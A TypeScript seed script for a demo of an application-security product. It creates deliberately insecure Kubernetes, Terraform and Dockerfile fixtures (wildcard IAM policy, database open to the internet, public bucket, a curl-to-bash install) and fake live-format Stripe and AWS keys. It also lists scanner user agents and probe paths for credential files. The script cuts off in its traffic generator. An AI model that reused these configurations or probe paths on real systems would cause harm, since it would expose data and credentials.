const CHECKOUT_SERVICE = `---
apiVersion: v1
kind: Service
metadata:
  name: checkout-public
  namespace: shop
spec:
  type: LoadBalancer
  selector:
    app.kubernetes.io/name: checkout
  ports:
    - name: https
      port: 443
      targetPort: 8080
`;

const checkoutManifestV1 = (dbPassword: string) => `apiVersion: apps/v1
kind: Deployment
metadata:
  name: checkout
  namespace: shop
  labels:
    app.kubernetes.io/name: checkout
    app.kubernetes.io/part-of: acme-shop
spec:
  replicas: 3
  selector:
    matchLabels:
      app.kubernetes.io/name: checkout
  template:
    metadata:
      labels:
        app.kubernetes.io/name: checkout
    spec:
      serviceAccountName: checkout
      containers:
        - name: checkout
          image: ${CHECKOUT_IMAGE}:2.13.0
          ports:
            - containerPort: 8080
          securityContext:
            capabilities:
              add: ["NET_ADMIN"]
          env:
            - name: SPRING_PROFILES_ACTIVE
              value: prod
            - name: DB_PASSWORD
              value: "${dbPassword}"
        - name: log-shipper
          image: fluent/fluent-bit:latest
${CHECKOUT_SERVICE}`;

const CHECKOUT_MANIFEST_V2 = `apiVersion: apps/v1
kind: Deployment
metadata:
  name: checkout
  namespace: shop
  labels:
    app.kubernetes.io/name: checkout
    app.kubernetes.io/part-of: acme-shop
spec:
  replicas: 3
  selector:
    matchLabels:
      app.kubernetes.io/name: checkout
  template:
    metadata:
      labels:
        app.kubernetes.io/name: checkout
    spec:
      serviceAccountName: checkout
      securityContext:
        runAsNonRoot: true
        runAsUser: 10001
      containers:
        - name: checkout
          image: ${CHECKOUT_IMAGE}:2.14.3
          ports:
            - containerPort: 8080
          securityContext:
            allowPrivilegeEscalation: false
            readOnlyRootFilesystem: true
            capabilities:
              drop: ["ALL"]
          resources:
            requests:
              cpu: 500m
              memory: 768Mi
            limits:
              cpu: "2"
              memory: 1536Mi
          env:
            - name: SPRING_PROFILES_ACTIVE
              value: prod
            - name: DB_PASSWORD
              valueFrom:
                secretKeyRef:
                  name: checkout-db
                  key: password
        - name: log-shipper
          image: fluent/fluent-bit:3.0.7
${CHECKOUT_SERVICE}`;

function paymentsPlan(): string {
  const res = (type: string, name: string, values: Json) => ({ address: `${type}.${name}`, mode: 'managed', type, name, provider_name: 'registry.terraform.io/hashicorp/aws', schema_version: 0, values });
  const resources = [
    res('aws_s3_bucket', 'receipts', { bucket: 'acme-payments-receipts', force_destroy: false, tags: { service: 'payments' } }),
    res('aws_s3_bucket_acl', 'receipts', { bucket: 'acme-payments-receipts', acl: 'public-read' }),
    res('aws_security_group', 'payments_db', {
      name: 'payments-db',
      description: 'Postgres for the payments service',
      vpc_id: 'vpc-0a1b2c3d4e5f60789',
      ingress: [
        { description: 'Postgres', from_port: 5432, to_port: 5432, protocol: 'tcp', cidr_blocks: ['0.0.0.0/0'], ipv6_cidr_blocks: [], self: false },
      ],
      egress: [{ from_port: 0, to_port: 0, protocol: '-1', cidr_blocks: ['0.0.0.0/0'] }],
    }),
    res('aws_db_instance', 'payments', {
      identifier: 'payments-prod',
      engine: 'postgres',
      engine_version: '15.5',
      instance_class: 'db.r6g.large',
      allocated_storage: 200,
      publicly_accessible: true,
      storage_encrypted: false,
      multi_az: true,
      backup_retention_period: 7,
      deletion_protection: true,
    }),
    res('aws_iam_role_policy', 'payments_worker', {
      name: 'payments-worker',
      role: 'payments-worker',
      policy: JSON.stringify({ Version: '2012-10-17', Statement: [{ Sid: 'TemporaryDebug', Effect: 'Allow', Action: '*', Resource: '*' }] }),
    }),
    res('aws_kms_key', 'payments', { description: 'payments secrets', enable_key_rotation: true }),
    res('aws_lb', 'payments', { name: 'payments-internal', internal: true, load_balancer_type: 'application' }),
    res('aws_lb_listener', 'payments_http', { port: 80, protocol: 'HTTP', default_action: [{ type: 'forward', target_group_arn: 'arn:aws:elasticloadbalancing:us-east-1:123456789012:targetgroup/payments/6d0ecf831eec9f09' }] }),
    res('aws_lb_listener', 'payments_https', { port: 443, protocol: 'HTTPS', ssl_policy: 'ELBSecurityPolicy-TLS13-1-2-2021-06', default_action: [{ type: 'forward' }] }),
  ];
  return JSON.stringify(
    {
      format_version: '1.2',
      terraform_version: '1.7.5',
      planned_values: { root_module: { resources } },
      resource_changes: resources.map((r) => ({ address: r.address, mode: r.mode, type: r.type, name: r.name, provider_name: r.provider_name, change: { actions: ['create'], before: null, after: r.values } })),
    },
    null,
    2,
  );
}

const frontendDockerfile = (analyticsKey: string) => `# syntax=docker/dockerfile:1.7
FROM node:latest AS build
WORKDIR /app
ADD https://assets.acme-shop.example/brand/assets-2024.12.tar.gz /app/assets.tar.gz
RUN curl -fsSL https://get.pnpm.io/install.sh | bash -
COPY package.json package-lock.json ./
RUN npm ci
COPY . .
ENV ANALYTICS_API_KEY=${analyticsKey}
RUN npm run build

FROM node:20-bookworm-slim
WORKDIR /app
ENV NODE_ENV=production
COPY --from=build /app/.next/standalone ./
COPY --from=build /app/.next/static ./.next/static
COPY --from=build /app/public ./public
EXPOSE 3000
CMD ["node", "server.js"]
`;

const CHECKOUT_SPEC = {
  openapi: '3.0.3',
  info: { title: 'Checkout API', version: '2.14.0', description: 'Carts, coupons and orders for the Acme shop.' },
  servers: [{ url: 'http://checkout.shop.svc.cluster.local:8080' }],
  security: [{ bearerAuth: [] }],
  paths: {
    '/checkout': {
      post: {
        operationId: 'placeOrder',
        summary: 'Place an order for the current cart',
        requestBody: { required: true, content: { 'application/json': { schema: { $ref: '#/components/schemas/CheckoutRequest' } } } },
        responses: { '201': { description: 'Order placed' }, '402': { description: 'Payment declined' }, '409': { description: 'Inventory changed' } },
      },
    },
    '/cart/items': {
      post: {
        operationId: 'addCartItem',
        summary: 'Add an item to the cart',
        requestBody: { required: true, content: { 'application/json': { schema: { $ref: '#/components/schemas/CartItem' } } } },
        responses: { '200': { description: 'Updated cart' } },
      },
    },
    '/cart/coupon': {
      post: {
        operationId: 'applyCoupon',
        summary: 'Apply a coupon code (replaced by promotions in 2.12)',
        deprecated: true,
        responses: { '200': { description: 'Coupon applied' }, '404': { description: 'Unknown code' } },
      },
    },
    '/orders/{orderId}': {
      get: {
        operationId: 'getOrder',
        summary: 'Fetch an order',
        parameters: [{ name: 'orderId', in: 'path', required: true, schema: { type: 'string' } }],
        responses: { '200': { description: 'The order' }, '404': { description: 'Not found' } },
      },
    },
    '/health': { get: { operationId: 'health', summary: 'Liveness probe', security: [], responses: { '200': { description: 'Healthy' } } } },
  },
  components: {
    securitySchemes: { bearerAuth: { type: 'http', scheme: 'bearer', bearerFormat: 'JWT' } },
    schemas: {
      CartItem: { type: 'object', required: ['sku', 'quantity'], properties: { sku: { type: 'string' }, quantity: { type: 'integer', minimum: 1 } } },
      CheckoutRequest: {
        type: 'object',
        required: ['email', 'shipping'],
        properties: {
          email: { type: 'string', format: 'email' },
          shipping: { type: 'object', properties: { name: { type: 'string' }, phone: { type: 'string' }, country: { type: 'string' } } },
        },
      },
    },
  },
};

const PAYMENTS_SPEC = {
  swagger: '2.0',
  info: { title: 'Payments API', version: '1.30.0', description: 'Charges, captures and refunds through the card processor.' },
  host: 'payments.shop.svc.cluster.local:8080',
  basePath: '/v1',
  schemes: ['http'],
  consumes: ['application/json'],
  produces: ['application/json'],
  securityDefinitions: { apiKey: { type: 'apiKey', in: 'header', name: 'Authorization' } },
  security: [{ apiKey: [] }],
  paths: {
    '/charges': {
      post: {
        operationId: 'createCharge',
        summary: 'Authorize a card payment',
        parameters: [{ name: 'body', in: 'body', required: true, schema: { type: 'object', properties: { amount: { type: 'integer' }, currency: { type: 'string' }, order_id: { type: 'string' } } } }],
        responses: { '201': { description: 'Charge created' }, '402': { description: 'Declined' } },
      },
    },
    '/charges/{chargeId}': {
      get: { operationId: 'getCharge', summary: 'Fetch a charge', parameters: [{ name: 'chargeId', in: 'path', required: true, type: 'string' }], responses: { '200': { description: 'The charge' } } },
    },
    '/charges/{chargeId}/capture': {
      post: { operationId: 'captureCharge', summary: 'Capture an authorized charge', parameters: [{ name: 'chargeId', in: 'path', required: true, type: 'string' }], responses: { '200': { description: 'Captured' } } },
    },
    '/health': { get: { operationId: 'health', summary: 'Liveness probe', security: [], responses: { '200': { description: 'Healthy' } } } },
  },
};

// ------------------------------------------------------------------ traffic

const BROWSERS = [
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0',
  'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
];
const MOBILE = ['AcmeShop/5.12.0 (iPhone; iOS 17.5; Scale/3.00)', 'AcmeShop/5.12.0 (Android 14; Pixel 8)', 'AcmeShop/5.11.2 (iPad; iOS 17.4; Scale/2.00)'];
const FIREFOX = 'Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0';
const HEADLESS = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/124.0.6367.207 Safari/537.36';
const SQLMAP = 'sqlmap/1.8.4#stable (https://sqlmap.org)';
const NUCLEI = 'Nuclei - Open-source project (github.com/projectdiscovery/nuclei)';
const PROBE = 'kube-probe/1.29';
const SEARCHES = ['running shoes', 'rain jacket', 'espresso grinder', 'yoga mat', 'desk lamp', 'wireless earbuds', 'merino socks', 'trail backpack', 'cast iron pan', 'usb-c hub'];
const FIRST = ['maya', 'liam', 'sofia', 'noah', 'aisha', 'mateo', 'yuki', 'oliver', 'zara', 'ethan', 'ines', 'kofi'];
const LAST = ['garcia', 'smith', 'patel', 'kim', 'nguyen', 'jensen', 'okoro', 'silva', 'weber', 'ito'];
const STUFFED = ['m.alvarez', 'j.chen', 'priya.n', 't.okafor', 's.kowalski', 'r.haddad', 'e.lindqvist', 'k.tanaka', 'a.moreau', 'd.mensah', 'l.rossi', 'h.novak'].map((u) => `${u}@example.com`);
const LIVE_RECON = ['/.env', '/.git/HEAD', '/.aws/credentials', '/.DS_Store', '/server-status', '/.svn/entries', '/backup.sql', '/wp-config.php.bak', '/docker-compose.yml', '/.npmrc'];

const EXPRESS = '@opentelemetry/instrumentation-express';
const OTELGRPC = 'go.opentelemetry.io/contrib/instrumentation/google.golang.org/grpc/otelgrpc';
const PY_REQUESTS = 'opentelemetry.instrumentation.requests';
const PY_JINJA2 = 'opentelemetry.instrumentation.jinja2';
/** Packages checkout declares through the appsec.dependencies resource attribute (OpenTelemetry Java agent extension). */
const CHECKOUT_DECLARED = ['pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1', 'pkg:maven/org.springframework/spring-beans@5.3.15'];
const PUBLIC_HOST: Record<string, string> = { 'web-frontend': 'shop.acme.example', 'api-gateway': 'api.acme.example' };
const CHECKOUT_LB = 'a4f1c2e9b7d34c1f8e2a-1873465521.us-east-1.elb.amazonaws.com';

const LODASH_STACK = `TypeError: Cannot read properties of undefined (reading 'price')
    at baseGet (/app/node_modules/lodash/lodash.js:3111:24)
    at Function.get (/app/node_modules/lodash/lodash.js:13125:40)
    at cartTotals (/app/server/cart.js:48:22)
    at handleCart (/app/server/cart.js:91:17)
    at Layer.handle [as handle_request] (/app/node_modules/express/lib/router/layer.js:95:5)
    at next (/app/node_modules/express/lib/router/route.js:149:13)`;
const GO_PANIC_STACK = `goroutine 18723 [running]:
golang.org/x/net/http2.(*serverConn).runHandler.func1()
	/go/pkg/mod/golang.org/x/net@v0.22.0/http2/server.go:2141 +0x1b4
panic({0x1031c40?, 0x1a6b7f0?})
	/usr/local/go/src/runtime/panic.go:770 +0x132
github.com/acme/shop/api-gateway/internal/catalog.(*Client).Product(0x0, {0x13f5a90, 0xc0004a2380}, {0xc00031e0a8, 0x8})
	/src/internal/catalog/client.go:88 +0x2a
github.com/go-chi/chi/v5.(*Mux).routeHTTP(0xc000146060, {0x13f5a90, 0xc0004a2380}, 0xc000622240)
	/go/pkg/mod/github.com/go-chi/chi/v5@v5.0.12/mux.go:443 +0x216`;
const PIL_STACK = `Traceback (most recent call last):
  File "/usr/local/lib/python3.12/site-packages/starlette/middleware/errors.py", line 164, in __call__
    await self.app(scope, receive, _send)
  File "/app/search/api/images.py", line 41, in index_image
    image = Image.open(io.BytesIO(payload))
  File "/usr/local/lib/python3.12/site-packages/PIL/Image.py", line 3309, in open
    raise UnidentifiedImageError(msg)
PIL.UnidentifiedImageError: cannot identify image file <_io.BytesIO object at 0x7f9c1e2b3d10>`;

/** One HTTP request as the server's OpenTelemetry instrumentation records it. */
interface Req {
  svc: Service;
  t: number;
  method: string;
  /** http.route (null: the framework matched no route). */
  route: string | null;
  /** Span name when it differs from "METHOD route". */
  resource?: string;
  path: string;
  query?: string;
  status: number;
  ip: string;
  ua?: string;
  headers?: Record<string, string>;
  body?: Json | string;
  attrs?: Json;
  error?: { type: string; message: string; stack: string };
  /** Child spans from other instrumentation libraries: [scope, span name]. */
  scopes?: Array<[string, string]>;
  ms?: number;
}

const BACKDATED: Array<[string, string[]]> = [
  ['appsec_sboms', ['created_at']],
  ['appsec_packages', ['first_seen']],
  ['appsec_findings', ['first_seen', 'last_seen', 'fixed_at', 'status_at', 'updated_at']],
  ['appsec_scans', ['created_at']],
  ['appsec_api_specs', ['created_at', 'updated_at']],
];

export const seed: DemoSeed = async (kit) => {
  const { ctx, api, story } = kit;
  const T = kit.start;
  const shop = createShop(T);
  const rand = new Random(seeded(0xa95ec));
  const { ada, grace, alan, katherine } = story.people;
  const svc = shop.services;

  const pickFrom = (alphabet: string, n: number) => Array.from({ length: n }, () => alphabet.charAt(Math.floor(rand.next() * alphabet.length))).join('');
  const ALNUM = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
  const alnum = (n: number) => pickFrom(ALNUM, n);
  const upper = (n: number) => pickFrom('ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', n);
  const uuid = () => `${rand.hex(8)}-${rand.hex(4)}-4${rand.hex(3)}-${rand.pick(['8', '9', 'a', 'b'])}${rand.hex(3)}-${rand.hex(12)}`;
  const integrity = () => `sha512-${pickFrom(`${ALNUM}+/`, 86)}==`;

  /** Runs `fn`, then moves the timestamps it wrote to `sim` (manifests, scans and specs uploaded in the past). */
  const at = async <T>(sim: number, fn: () => Promise<T>): Promise<T> => {
    const t0 = iso(Date.now() - 5 * SECOND);
    const out = await fn();
    for (const [table, cols] of BACKDATED) {
      for (const col of cols) {
        await ctx.db.execute(sql`update ${sql.identifier(table)} set ${sql.identifier(col)} = ${iso(sim)}::timestamptz where ${sql.identifier(col)} >= ${t0}::timestamptz`);
      }
    }
    return out;
  };

  const backdateAlert = async (id: number, t: { created: number; acknowledged?: number; resolved?: number }) => {
    const when = (ms: number | undefined) => (ms === undefined ? undefined : new Date(ms));
    await ctx.db
      .update(alerts)
      .set({ createdAt: when(t.created), lastEventAt: when(t.created), updatedAt: when(t.resolved ?? t.acknowledged ?? t.created), acknowledgedAt: when(t.acknowledged), resolvedAt: when(t.resolved) })
      .where(eq(alerts.id, id));
    const logs = await ctx.db.select({ id: alertLogs.id, event: alertLogs.event }).from(alertLogs).where(eq(alertLogs.alertId, id)).orderBy(asc(alertLogs.id));
    for (const [i, log] of logs.entries()) {
      const ms =
        log.event === 'acknowledged' ? t.acknowledged : log.event === 'resolved' ? t.resolved : log.event === 'note' ? (t.acknowledged ?? t.created) + 2 * MINUTE : t.created + i * SECOND;
      await ctx.db.update(alertLogs).set({ createdAt: new Date(ms ?? t.created) }).where(eq(alertLogs.id, log.id));
    }
    await ctx.db.update(notifications).set({ createdAt: new Date(t.created), scheduledAt: new Date(t.created) }).where(eq(notifications.alertId, id));
  };

  // ---------------------------------------------------------------- paging and settings
  const policy = await api<{ id: string }>('POST', '/escalation-policies', {
    name: 'Application security',
    description: 'Critical attack signals from App security: the security on-call first, then the platform leads.',
    repeat: 2,
    steps: [
      { delayMinutes: 10, targets: [{ type: 'user', id: katherine.id }, { type: 'channel', id: story.opsChannelId }] },
      { delayMinutes: 15, targets: [{ type: 'user', id: alan.id }, { type: 'user', id: grace.id }] },
    ],
  });
  const pagingService = await api<{ id: string }>('POST', '/services', {
    name: 'Application Security',
    description: 'Attack signals from App security (Log4Shell, SSRF, account takeover…).',
    escalationPolicyId: policy.id,
  });
  await saveAppsecSettings(ctx, {
    osvMode: 'offline',
    pagingServiceId: pagingService.id,
    pageSeverity: 'critical',
    detection: { enabled: true, logs: true, windowMinutes: 10, bruteForceThreshold: 20, credentialStuffingUsers: 10, autoResolveHours: 24, allowlist: ['10.42.0.0/16'] },
    denylist: { enabled: true, autoBlock: true, autoBlockSeverity: 'critical', autoBlockMinutes: 24 * 60 },
    digest: { enabled: true, channelIds: [story.opsChannelId], dayOfWeek: 1, hour: 9 },
  });
  await importOsvDump(ctx, JSON.stringify(ADVISORIES.map(osvRecord)));

  // ---------------------------------------------------------------- dependencies (SCA and licenses)
  const manifest = (service: string, filename: string, version: string, content: string, source: 'ci' | 'api' = 'ci') =>
    ingestManifest(ctx, { service, filename, version, content, source, userId: null });
  const javaTool = { name: 'cyclonedx-maven-plugin', version: '2.7.11' };
  const checkoutApp = (version: string) => ({ group: 'com.acme.shop', name: 'checkout', version });
  await at(T - 28 * DAY, () =>
    manifest('checkout', 'target/bom.json', '2.13.0', cyclonedx('maven', checkoutApp('2.13.0'), checkoutPackages({ jackson: '2.13.2', commonsText: '1.9', postgresql: '42.3.1' }), CHECKOUT_DIRECT, javaTool, T - 28 * DAY, uuid())),
  );
  await at(T - 21 * DAY, () => manifest('web-frontend', 'package-lock.json', '1.41.0', packageLock({ name: 'web-frontend', version: '1.41.0' }, frontendPackages({ axios: '1.5.1', express: '4.18.2', semver: '7.5.1' }), FRONTEND_DIRECT, FRONTEND_DEV, integrity)));
  await at(T - 18 * DAY, () => manifest('payments', 'go.mod', '1.30.0', paymentsMod({ grpc: 'v1.58.2', net: 'v0.17.0', crypto: 'v0.14.0' })));
  await at(T - 15 * DAY, () => manifest('api-gateway', 'go.mod', '3.8.2', GATEWAY_MOD));
  await at(T - 12 * DAY, () =>
    manifest('search', 'sbom.cdx.json', '0.19.4', cyclonedx('pypi', { name: 'search', version: '0.19.4' }, SEARCH_PACKAGES, SEARCH_DIRECT, { name: 'cyclonedx-py', version: '4.1.2' }, T - 12 * DAY, uuid())),
  );
  await at(T - 9 * DAY, () =>
    manifest('checkout', 'target/bom.json', '2.14.3', cyclonedx('maven', checkoutApp('2.14.3'), checkoutPackages({ jackson: '2.14.2', commonsText: '1.10.0', postgresql: '42.3.1' }), CHECKOUT_DIRECT, javaTool, T - 9 * DAY, uuid())),
  );
  await at(T - 6 * DAY, () => manifest('payments', 'go.mod', '1.31.0', paymentsMod({ grpc: 'v1.64.1', net: 'v0.25.0', crypto: 'v0.21.0' })));
  await at(T - 2 * DAY, () => manifest('web-frontend', 'package-lock.json', '1.42.1', packageLock({ name: 'web-frontend', version: '1.42.1' }, frontendPackages({ axios: '1.6.8', express: '4.19.2', semver: '7.5.1' }), FRONTEND_DIRECT, FRONTEND_DEV, integrity)));
  await at(shop.story.frontendDeploy, () =>
    manifest('web-frontend', 'package-lock.json', '1.43.0', packageLock({ name: 'web-frontend', version: '1.43.0' }, frontendPackages({ axios: '1.6.8', express: '4.19.2', semver: '7.6.0' }), FRONTEND_DIRECT, FRONTEND_DEV, integrity)),
  );
  await at(shop.story.checkoutDeploy, () =>
    manifest('checkout', 'target/bom.json', '2.15.0', cyclonedx('maven', checkoutApp('2.15.0'), checkoutPackages({ jackson: '2.14.2', commonsText: '1.10.0', postgresql: '42.3.8' }), CHECKOUT_DIRECT, javaTool, shop.story.checkoutDeploy, uuid())),
  );
  await at(shop.story.checkoutDeploy + 2 * MINUTE, () => manifest('order-worker', 'gradle.lockfile', '2.15.0', WORKER_LOCK));

  // ---------------------------------------------------------------- IaC and secrets
  const scan = (kind: 'iac' | 'secrets', service: string, filename: string, content: string, source = 'ci') => runScan(ctx, { kind, service, filename, content, source, userId: null });
  await at(T - 25 * DAY, () => scan('iac', 'checkout', 'k8s/checkout.yaml', checkoutManifestV1(alnum(20))));
  await at(T - 20 * DAY, () => scan('iac', 'payments', 'infra/payments.tfplan.json', paymentsPlan()));
  await at(T - 10 * DAY, () => scan('iac', 'web-frontend', 'Dockerfile', frontendDockerfile(alnum(32))));
  await at(T - 8 * DAY, () => scan('iac', 'checkout', 'k8s/checkout.yaml', CHECKOUT_MANIFEST_V2));
  const stripePrefix = 'sk_' + 'live_';
  const envFile = [
    '# payments: production environment (rendered by deploy/render-env.sh)',
    `STRIPE_SECRET_KEY=${stripePrefix}${alnum(24)}`,
    `AWS_ACCESS_KEY_ID=AKIA${upper(16)}`,
    `AWS_SECRET_ACCESS_KEY=${pickFrom(`${ALNUM}/+`, 40)}`,
    `SLACK_WEBHOOK_URL=https://hooks.slack.com/services/T${upper(8)}/B${upper(10)}/${alnum(24)}`,
    `DATABASE_URL=postgres://payments:${alnum(20)}@db.payments.internal:5432/payments`,
    `SESSION_SECRET="${alnum(23)}${rand.int(0, 9)}"`,
    'LOG_LEVEL=info',
    '',
  ].join('\n');
  await at(T - 4 * DAY, () => scan('secrets', 'payments', 'deploy/payments.env', envFile, 'ui'));

  // ---------------------------------------------------------------- API specs
  await at(T - 16 * DAY, () => putSpec(ctx, 'checkout', JSON.stringify(CHECKOUT_SPEC, null, 2), ada.id));
  await at(T - 14 * DAY, () => putSpec(ctx, 'payments', JSON.stringify(PAYMENTS_SPEC, null, 2), ada.id));

  // ---------------------------------------------------------------- traffic and attacks
  const spansOf = (r: Req): SpanInput[] => {
    const traceId = rand.hex(32);
    const spanId = rand.hex(16);
    const pod = rand.pick(r.svc.pods);
    const version = shop.versionAt(r.svc, r.t);
    const resourceAttributes: Json = { ...resourceOf(r.svc, pod, version, true), ...(r.svc === svc.checkout ? { 'appsec.dependencies': CHECKOUT_DECLARED } : {}) };
    const startUs = Math.round(r.t * 1000);
    const durationUs = Math.max(300, Math.round((r.ms ?? 20) * 1000));
    const resource = r.resource ?? `${r.method} ${r.route ?? r.path}`;
    const headers: Record<string, string> = { 'x-request-id': uuid(), ...r.headers };
    const publicHost = PUBLIC_HOST[r.svc.name];
    const attributes: Json = {
      'http.request.method': r.method,
      ...(r.route ? { 'http.route': r.route } : {}),
      'url.path': r.path,
      ...(r.query ? { 'url.query': r.query } : {}),
      'url.scheme': publicHost ? 'https' : 'http',
      'http.response.status_code': r.status,
      'server.address': publicHost ?? `${r.svc.name}.shop.svc.cluster.local`,
      'server.port': publicHost ? 443 : 8080,
      'network.protocol.version': '1.1',
      'client.address': r.ip,
      ...(r.ua ? { 'user_agent.original': r.ua } : {}),
      ...Object.fromEntries(Object.entries(headers).map(([k, v]) => [`http.request.header.${k}`, [v]])),
      ...(r.body !== undefined ? { 'http.request.body': typeof r.body === 'string' ? r.body : JSON.stringify(r.body) } : {}),
      ...r.attrs,
    };
    const failed = Boolean(r.error) || r.status >= 500;
    const root: SpanInput = {
      traceId,
      spanId,
      service: r.svc.name,
      name: resource,
      resource,
      kind: 'server',
      startUs,
      durationUs,
      status: failed ? 'error' : 'unset',
      ...(r.error ? { statusMessage: r.error.message } : {}),
      env: ENV,
      host: pod.host.name,
      version,
      attributes,
      resourceAttributes,
      events: r.error
        ? [{ timeUs: startUs + Math.round(durationUs * 0.9), name: 'exception', attributes: { 'exception.type': r.error.type, 'exception.message': r.error.message, 'exception.stacktrace': r.error.stack } }]
        : [],
      links: [],
    };
    const children = (r.scopes ?? []).map(
      ([scope, name], i): SpanInput => ({
        traceId,
        spanId: rand.hex(16),
        parentSpanId: spanId,
        service: r.svc.name,
        name,
        resource: name,
        kind: 'internal',
        startUs: startUs + Math.round(durationUs * (0.1 + 0.25 * i)),
        durationUs: Math.max(100, Math.round(durationUs * 0.4)),
        status: 'unset',
        env: ENV,
        host: pod.host.name,
        version,
        attributes: { 'otel.scope.name': scope },
        resourceAttributes,
        events: [],
        links: [],
      }),
    );
    return [root, ...children];
  };

  const browserIp = () => rand.pick([() => `192.0.2.${rand.int(10, 60)}`, () => `198.51.100.${rand.int(40, 120)}`, () => `203.0.113.${rand.int(10, 60)}`])();
  const podIp = (s: Service) => rand.pick(s.pods).ip;
  const nodeIp = (s: Service) => rand.pick(s.pods).host.ip;
  const sku = () => `sku-${rand.int(1000, 1999)}`;
  const term = () => encodeURIComponent(rand.pick(SEARCHES)).replace(/%20/g, '+');
  const email = () => `${rand.pick(FIRST)}.${rand.pick(LAST)}${rand.int(1, 99)}@${rand.pick(['example.com', 'example.net', 'example.org'])}`;
  const phone = () => `+1-555-01${rand.int(10, 99)}`;
  const bearer = { authorization: 'Bearer [redacted]' };
  const cookie = { cookie: 'session=[redacted]' };
  const browser = (headers: Record<string, string> = rand.chance(0.4) ? cookie : {}) => ({ ip: browserIp(), ua: rand.pick(BROWSERS), headers });
  const probe = (s: Service) => ({ ip: nodeIp(s), ua: PROBE, headers: {} });

  type Gen = [weight: number, make: (t: number) => Req];
  const fe = svc.frontend;
  const gw = svc.gateway;
  const co = svc.checkout;
  const pay = svc.payments;
  const se = svc.search;
  const frontendRoutes: Gen[] = [
    [18, (t) => ({ svc: fe, t, method: 'GET', route: '/', path: '/', status: 200, ...browser(), ms: rand.lat(90) })],
    [26, (t) => ({ svc: fe, t, method: 'GET', route: '/products/[id]', path: `/products/${sku()}`, status: 200, ...browser(), ms: rand.lat(110) })],
    [12, (t) => ({ svc: fe, t, method: 'GET', route: '/search', path: '/search', query: `q=${term()}`, status: 200, ...browser(), ms: rand.lat(140) })],
    [10, (t) => ({ svc: fe, t, method: 'GET', route: '/_next/image', path: '/_next/image', query: `url=%2Fimages%2Fproducts%2F${sku()}.jpg&w=${rand.pick([384, 640, 828])}&q=75`, status: 200, ...browser(), ms: rand.lat(35) })],
    [
      9,
      (t) => ({
        svc: fe,
        t,
        method: 'POST',
        route: '/api/cart',
        path: '/api/cart',
        status: 200,
        ...browser(cookie),
        body: { productId: sku(), quantity: rand.int(1, 3) },
        ...(rand.chance(0.6) ? { scopes: [[EXPRESS, 'request handler - /api/cart']] as Array<[string, string]> } : {}),
        ms: rand.lat(60),
      }),
    ],
    [
      5,
      (t) => {
        const user = email();
        const failed = rand.chance(0.12);
        return { svc: fe, t, method: 'POST', route: '/api/login', path: '/api/login', status: failed ? 401 : 200, ...browser({}), body: { email: user }, attrs: { 'usr.login': user }, scopes: [[EXPRESS, 'request handler - /api/login']], ms: rand.lat(180) };
      },
    ],
    [8, (t) => ({ svc: fe, t, method: 'GET', route: '/api/health', path: '/api/health', status: 200, ...probe(fe), ms: rand.lat(3) })],
    [4, (t) => ({ svc: fe, t, method: 'GET', route: '/api/payments/health', path: '/api/payments/health', status: 200, ip: `10.42.${rand.int(0, 2)}.${rand.int(10, 250)}`, ua: 'Opsvorn-Uptime/1.0', headers: {}, ms: rand.lat(25) })],
  ];
  const mobileOrFrontend = () => (rand.chance(0.3) ? { ip: browserIp(), ua: rand.pick(MOBILE), headers: bearer } : { ip: podIp(fe), ua: 'node', headers: rand.chance(0.5) ? bearer : {} });
  const gatewayRoutes: Gen[] = [
    [30, (t) => ({ svc: gw, t, method: 'GET', route: '/api/products/{id}', path: `/api/products/${sku()}`, status: 200, ...mobileOrFrontend(), scopes: [[OTELGRPC, 'acme.catalog.v1.Catalog/GetProduct']], ms: rand.lat(28) })],
    [16, (t) => ({ svc: gw, t, method: 'GET', route: '/api/search', path: '/api/search', query: `q=${term()}&limit=20`, status: 200, ...mobileOrFrontend(), ms: rand.lat(70) })],
    [14, (t) => ({ svc: gw, t, method: 'GET', route: '/api/home', path: '/api/home', status: 200, ...mobileOrFrontend(), scopes: [[OTELGRPC, 'acme.recs.v1.Recommendations/ForUser']], ms: rand.lat(45) })],
    [10, (t) => ({ svc: gw, t, method: 'POST', route: '/api/cart/items', path: '/api/cart/items', status: 200, ...mobileOrFrontend(), headers: bearer, body: { sku: sku(), quantity: rand.int(1, 2) }, ms: rand.lat(40) })],
    [8, (t) => ({ svc: gw, t, method: 'GET', route: '/api/health', path: '/api/health', status: 200, ...probe(gw), ms: rand.lat(2) })],
  ];
  const fromGateway = () => ({ ip: podIp(gw), ua: 'Go-http-client/1.1', headers: bearer });
  const checkoutRoutes: Gen[] = [
    [
      30,
      (t) => ({
        svc: co,
        t,
        method: 'POST',
        route: '/checkout',
        path: '/checkout',
        status: rand.chance(0.03) ? 409 : 201,
        ...fromGateway(),
        body: { email: email(), shipping: { phone: phone(), country: rand.pick(['US', 'CA', 'GB', 'DE']) } },
        ms: rand.lat(260),
      }),
    ],
    [30, (t) => ({ svc: co, t, method: 'POST', route: '/cart/items', path: '/cart/items', status: 200, ...fromGateway(), body: { sku: sku(), quantity: rand.int(1, 3) }, ms: rand.lat(35) })],
    [10, (t) => ({ svc: co, t, method: 'GET', route: '/health', path: '/health', status: 200, ...probe(co), ms: rand.lat(3) })],
    [8, (t) => ({ svc: co, t, method: 'POST', route: '/cart/coupon', path: '/cart/coupon', status: rand.chance(0.3) ? 404 : 200, ...fromGateway(), body: { code: rand.pick(['WELCOME10', 'SPRING24', 'FREESHIP']) }, ms: rand.lat(30) })],
